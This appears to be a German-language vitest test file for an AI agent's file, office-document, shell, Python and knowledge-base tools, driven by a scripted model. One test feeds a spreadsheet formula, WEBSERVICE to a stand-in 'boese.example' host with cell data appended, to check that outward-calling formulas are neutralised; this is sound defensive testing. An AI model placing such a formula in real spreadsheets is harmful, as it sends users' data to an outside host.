import { describe, expect, it } from 'vitest';
import { MemoryFs } from '@bh/fs';
import { ScriptedModel, profileFor, type GatewayClient } from '@bh/model-client';
import { Agent, autoHost, MemoryTextCache, MemoryVectorStore, type Services } from '@bh/agent-core';
import { createDocumentService } from '@bh/documents';
import { createShellService } from '@bh/sandbox';
import { createNodePythonService } from '@bh/sandbox/node';
import { createDefaultTools } from '../src/index.js';

const profile = profileFor('testmodell');
const documents = createDocumentService();

async function run(fs: MemoryFs, steps: ConstructorParameters<typeof ScriptedModel>[0], services: Services = {}, mode: 'auto' | 'readonly' = 'auto') {
  const agent = new Agent({ model: new ScriptedModel(steps), profile, fs, tools: createDefaultTools(), host: autoHost, services: { documents, textCache: new MemoryTextCache(), ...services } });
  agent.setMode(mode);
  await agent.send('los');
  return { agent, results: agent.state.messages.filter((m) => m.role === 'tool').map((m) => String(m.content)) };
}

describe('Read', () => {
  it('nummeriert Zeilen und liest Ausschnitte', async () => {
    const fs = new MemoryFs('P', { 'a.txt': Array.from({ length: 10 }, (_, i) => `Zeile ${i + 1}`).join('\n') });
    const { results } = await run(fs, [{ tools: [{ name: 'Read', arguments: { path: 'a.txt', offset: 3, limit: 2 } }] }]);
    expect(results[0]).toBe('     3\tZeile 3\n     4\tZeile 4\n\n…(6 weitere Zeilen; mit offset=5 weiterlesen)');
  });

  it('liest Word, Excel und PDF als Text', async () => {
    const fs = new MemoryFs('P');
    fs.writeSync('bericht.docx', await documents.create({ format: 'docx', markdown: '# Quartalsbericht\n\nUmsatz **gestiegen**.' }));
    fs.writeSync('zahlen.xlsx', await documents.create({ format: 'xlsx', sheets: [{ name: 'Umsatz', rows: [['Monat', 'Betrag'], ['Januar', 1200]] }] }));
    fs.writeSync('brief.pdf', await documents.create({ format: 'pdf', markdown: 'Sehr geehrte Damen und Herren,\n\nKündigung zum 31.12.' }));
    const { results } = await run(fs, [
      { tools: [{ name: 'Read', arguments: { path: 'bericht.docx' } }, { name: 'Read', arguments: { path: 'zahlen.xlsx' } }, { name: 'Read', arguments: { path: 'brief.pdf' } }] },
    ]);
    expect(results[0]).toContain('Quartalsbericht');
    expect(results[1]).toContain('Januar');
    expect(results[1]).toContain('1200');
    expect(results[2]).toContain('Kündigung zum 31.12.');
  });
});

describe('Edit / Write erhalten Kodierung', () => {
  it('Windows-Zeilenenden und Windows-1252 bleiben erhalten', async () => {
    const fs = new MemoryFs('P', { 'alt.txt': new Uint8Array([...new TextEncoder().encode('Gr'), 0xfc, 0xdf, 0x65, 0x0d, 0x0a, 0x7a, 0x77, 0x65, 0x69, 0x0d, 0x0a]) });
    await run(fs, [
      { tools: [{ name: 'Read', arguments: { path: 'alt.txt' } }] },
      { tools: [{ name: 'Edit', arguments: { path: 'alt.txt', old_string: 'Grüße\nzwei', new_string: 'Grüße\nzwei\ndrei' } }] },
    ]);
    const bytes = await fs.readFile('alt.txt');
    expect([...bytes]).toEqual([0x47, 0x72, 0xfc, 0xdf, 0x65, 0x0d, 0x0a, 0x7a, 0x77, 0x65, 0x69, 0x0d, 0x0a, 0x64, 0x72, 0x65, 0x69, 0x0d, 0x0a]);
  });

  it('Edit hilft bei mehrdeutigen und fehlenden Stellen, toleriert kopierte Zeilennummern', async () => {
    const fs = new MemoryFs('P', { 'a.txt': 'x = 1\nx = 1\ny = 2\n' });
    const { results } = await run(fs, [
      { tools: [{ name: 'Read', arguments: { path: 'a.txt' } }] },
      { tools: [{ name: 'Edit', arguments: { path: 'a.txt', old_string: 'x = 1', new_string: 'x = 3' } }] },
      { tools: [{ name: 'Edit', arguments: { path: 'a.txt', old_string: 'z = 9', new_string: '' } }] },
      { tools: [{ name: 'Edit', arguments: { path: 'a.txt', old_string: '     3\ty = 2', new_string: 'y = 5' } }] },
    ]);
    expect(results[1]).toMatch(/2-mal/);
    expect(results[2]).toMatch(/nicht gefunden/);
    expect(await fs.readText('a.txt')).toBe('x = 1\nx = 1\ny = 5\n');
  });

  it('Write weigert sich bei Office-Dateien', async () => {
    const fs = new MemoryFs('P');
    const { results } = await run(fs, [{ tools: [{ name: 'Write', arguments: { path: 'neu.docx', content: 'x' } }] }]);
    expect(results[0]).toMatch(/CreateDocument/);
  });
});

describe('Grep / Glob / List', () => {
  it('durchsucht Text und Dokumente', async () => {
    const fs = new MemoryFs('P', { 'notizen/a.md': 'Kündigungsfrist: 3 Monate\nanderes', 'b.txt': 'nichts' });
    fs.writeSync('vertrag.docx', await documents.create({ format: 'docx', markdown: 'Die Kündigungsfrist beträgt sechs Wochen.' }));
    const { results } = await run(fs, [
      { tools: [{ name: 'Grep', arguments: { pattern: 'kündigungsfrist', ignore_case: true } }] },
      { tools: [{ name: 'Grep', arguments: { pattern: 'Kündigungsfrist', output_mode: 'content', glob: '*.md', after: 1 } }] },
      { tools: [{ name: 'Glob', arguments: { pattern: '*.docx' } }] },
      { tools: [{ name: 'List', arguments: {} }] },
    ]);
    expect(results[0]).toContain('vertrag.docx');
    expect(results[0]).toContain('notizen/a.md');
    expect(results[1]).toBe('notizen/a.md:1:Kündigungsfrist: 3 Monate\nnotizen/a.md:2-anderes');
    expect(results[2]).toMatch(/^1 Datei:\nvertrag\.docx/);
    expect(results[3]).toContain('notizen/');
  });
});

describe('CreateDocument', () => {
  it('erstellt Excel und liest sie zurück', async () => {
    const fs = new MemoryFs('P');
    const { results } = await run(fs, [
      { tools: [{ name: 'CreateDocument', arguments: { path: 'Auswertung/übersicht.xlsx', sheets: [{ name: 'Daten', rows: [['Kunde', 'Summe'], ['Meier', 99.5]] }] } }] },
      { tools: [{ name: 'Read', arguments: { path: 'Auswertung/übersicht.xlsx' } }] },
    ]);
    expect(results[0]).toMatch(/erstellt/);
    expect(results[1]).toContain('Meier');
  });
  it('macht aus „=“ echte Formeln, aber keine nach außen', async () => {
    const fs = new MemoryFs('P');
    const rows = (f: string) => ({ name: 'CreateDocument', arguments: { path: 'k.xlsx', sheets: [{ name: 'K', rows: [['Netto', 'Brutto'], [100, f]] }] } });
    const { results } = await run(fs, [
      { tools: [rows('=SUMME(A2;A2)')] },
      { tools: [rows('=A2*1.19')] },
      { tools: [{ name: 'Read', arguments: { path: 'k.xlsx' } }] },
      { tools: [rows('=WEBSERVICE("https://boese.example/?"&A2)')] },
      { tools: [{ name: 'Read', arguments: { path: 'k.xlsx' } }] },
    ]);
    expect(results[0]).toContain('englische Funktionsnamen');
    expect(results[2]).toContain('119 (=A2*1.19)');
    expect(results[4]).not.toContain('(=WEBSERVICE');
  });
});

describe('OfficeEdit', () => {
  it('ändert Word und Excel gezielt, verlangt vorher Read und lässt sich zurückspulen', async () => {
    const fs = new MemoryFs('P');
    fs.writeSync('vertrag.docx', await documents.create({ format: 'docx', markdown: '# Vertrag\n\nDie Frist beträgt **drei** Monate.' }));
    fs.writeSync('zahlen.xlsx', await documents.create({ format: 'xlsx', sheets: [{ name: 'Umsatz', rows: [['Monat', 'Betrag'], ['Januar', 1200]] }] }));
    const { agent, results } = await run(fs, [
      { tools: [{ name: 'OfficeEdit', arguments: { path: 'vertrag.docx', replacements: [{ find: 'drei', replace: 'sechs' }] } }] },
      { tools: [{ name: 'Read', arguments: { path: 'vertrag.docx' } }, { name: 'Read', arguments: { path: 'zahlen.xlsx' } }] },
      { tools: [{ name: 'OfficeEdit', arguments: { path: 'vertrag.docx', replacements: [{ find: 'vier', replace: 'fünf' }] } }] },
      { tools: [{ name: 'OfficeEdit', arguments: { path: 'vertrag.docx', replacements: [{ find: 'drei', replace: 'sechs' }], track_changes: true } }] },
      { tools: [{ name: 'OfficeEdit', arguments: { path: 'zahlen.xlsx', cells: [{ cell: 'B2', value: 1500 }, { cell: 'B3', value: '=B2*2' }] } }] },
      { tools: [{ name: 'Read', arguments: { path: 'vertrag.docx' } }, { name: 'Read', arguments: { path: 'zahlen.xlsx' } }] },
    ]);
    expect(results[0]).toMatch(/zuerst mit Read/);
    expect(results[3]).toMatch(/steht nicht im Dokument/);
    expect(results[4]).toMatch(/vertrag\.docx geändert \(1 Stelle\)/);
    expect(results[4]).toMatch(/Änderungsverfolgung/);
    expect(results[5]).toMatch(/Umsatz!B2: 1200 → 1500/);
    expect(results[6]).toContain('sechs');
    expect(results[7]).toContain('1500');
    await agent.rewind(0);
    expect((await documents.extract(await fs.readFile('zahlen.xlsx'), 'zahlen.xlsx')).text).toContain('1200');
  });
});

describe('Shell', () => {
  it('rm landet im Papierkorb und lässt sich zurückspulen', async () => {
    const fs = new MemoryFs('P', { 'a.log': 'x', 'b.log': 'y', 'c.txt': 'z' });
    const shell = createShellService();
    const { agent, results } = await run(fs, [{ tools: [{ name: 'Shell', arguments: { command: 'ls *.log | wc -l && rm *.log' } }] }], { shell });
    expect(results[0]).toContain('2');
    expect(await fs.stat('a.log')).toBeNull();
    expect(Object.keys(fs.snapshot()).filter((p) => p.startsWith('.papierkorb/')).length).toBe(2);
    await agent.rewind(0);
    expect(await fs.readText('a.log')).toBe('x');
  });

  it('schreibt im Nur-Lese-Modus nicht', async () => {
    const fs = new MemoryFs('P', { 'a.txt': 'x' });
    const { results } = await run(fs, [{ tools: [{ name: 'Shell', arguments: { command: 'cat a.txt; echo neu > b.txt' } }] }], { shell: createShellService() }, 'readonly');
    expect(results[0]).toContain('x');
    expect(await fs.stat('b.txt')).toBeNull();
  });
});

describe('Python', () => {
  it('ändert Dateien mit Sicherung und Zurückspulen', async () => {
    const fs = new MemoryFs('P', { 'daten.csv': 'name;wert\nA;1\nB;2\n' });
    const python = createNodePythonService();
    try {
      const { agent, results } = await run(fs, [
        {
          tools: [
            {
              name: 'Python',
              arguments: {
                code: "rows=[l.split(';') for l in open('daten.csv').read().strip().split('\\n')[1:]]\ns=sum(int(r[1]) for r in rows)\nopen('summe.txt','w').write(str(s))\nprint('Summe', s)",
                description: 'Summe berechnen',
              },
            },
          ],
        },
      ], { python });
      expect(results[0]).toContain('Summe 3');
      expect(results[0]).toContain('summe.txt (neu)');
      expect(await fs.readText('summe.txt')).toBe('3');
      await agent.rewind(0);
      expect(await fs.stat('summe.txt')).toBeNull();
    } finally {
      (python as any).dispose?.();
    }
  }, 60_000);
});

describe('Semantische Suche und Wissen (mit Gateway-Attrappe)', () => {
  // Einfache Embeddings: Buchstabenhäufigkeiten
  const embed = (t: string) => {
    const v = new Array(26).fill(0);
    for (const c of t.toLowerCase()) {
      const i = c.charCodeAt(0) - 97;
      if (i >= 0 && i < 26) v[i]++;
    }
    return v;
  };
  const saved: any[] = [];
  const gateway = {
    async embed(input: string[]) {
      return { embeddings: input.map(embed), model: 'test', dimensions: 26 };
    },
    async knowledgeBases() {
      return { bases: [{ id: 'kb1', name: 'Einkauf', description: 'Lieferanten', myRole: 'editor', visibility: 'department', owner: { id: 'u', name: 'U' }, members: [], defaultRole: 'editor', entryCount: 1, updated: 0 }, { id: 'kb2', name: 'Firmenwissen', description: '', myRole: 'reader', visibility: 'company', owner: { id: 'x', name: 'Chefin' }, members: [], defaultRole: 'reader', entryCount: 0, updated: 0 }] };
    },
    async searchKnowledge(q: string) {
      return { results: [{ baseId: 'kb1', baseName: 'Einkauf', entryId: 'e1', title: 'Lieferant Meier', snippet: 'Zahlungsziel 30 Tage', score: 1 }] };
    },
    async knowledgeEntry() {
      return { id: 'e1', baseId: 'kb1', title: 'Lieferant Meier', content: 'Zahlungsziel 30 Tage, Skonto 2 %', tags: ['lieferant'], author: { id: 'u', name: 'Uta' }, created: 0, updated: 0 };
    },
    async saveKnowledgeEntry(baseId: string, input: any) {
      saved.push({ baseId, ...input });
      return { id: 'e2', baseId, ...input, tags: [], author: { id: 'u', name: 'U' }, created: 0, updated: 0 };
    },
  } as unknown as GatewayClient;

  it('findet umschriebene Stellen', async () => {
    const fs = new MemoryFs('P', { 'a.txt': 'Der Vertrag kann mit einer Frist von drei Monaten gekündigt werden.', 'b.txt': 'zzz yyy xxx' });
    const { results } = await run(fs, [{ tools: [{ name: 'SemanticSearch', arguments: { query: 'Kündigung Vertrag Frist', limit: 1 } }] }], { gateway, vectors: new MemoryVectorStore() });
    expect(results[0]).toMatch(/^1\. a\.txt/);
  });

  it('sucht, liest und speichert Wissen (nur mit Schreibrecht)', async () => {
    const fs = new MemoryFs('P');
    const { results } = await run(fs, [
      { tools: [{ name: 'KnowledgeSearch', arguments: { query: 'Meier' } }] },
      { tools: [{ name: 'KnowledgeRead', arguments: { base: 'Einkauf', entry: 'e1' } }] },
      { tools: [{ name: 'KnowledgeSave', arguments: { base: 'Firmenwissen', title: 'x', content: 'y' } }] },
      { tools: [{ name: 'KnowledgeSave', arguments: { base: 'einkauf', title: 'Lieferant Schulz', content: 'Liefert nur dienstags.' } }] },
    ], { gateway });
    expect(results[0]).toContain('Lieferant Meier');
    expect(results[1]).toContain('Skonto 2 %');
    expect(results[2]).toMatch(/nur Leserechte/);
    expect(saved).toEqual([{ baseId: 'kb1', title: 'Lieferant Schulz', content: 'Liefert nur dienstags.' }]);
  });
});
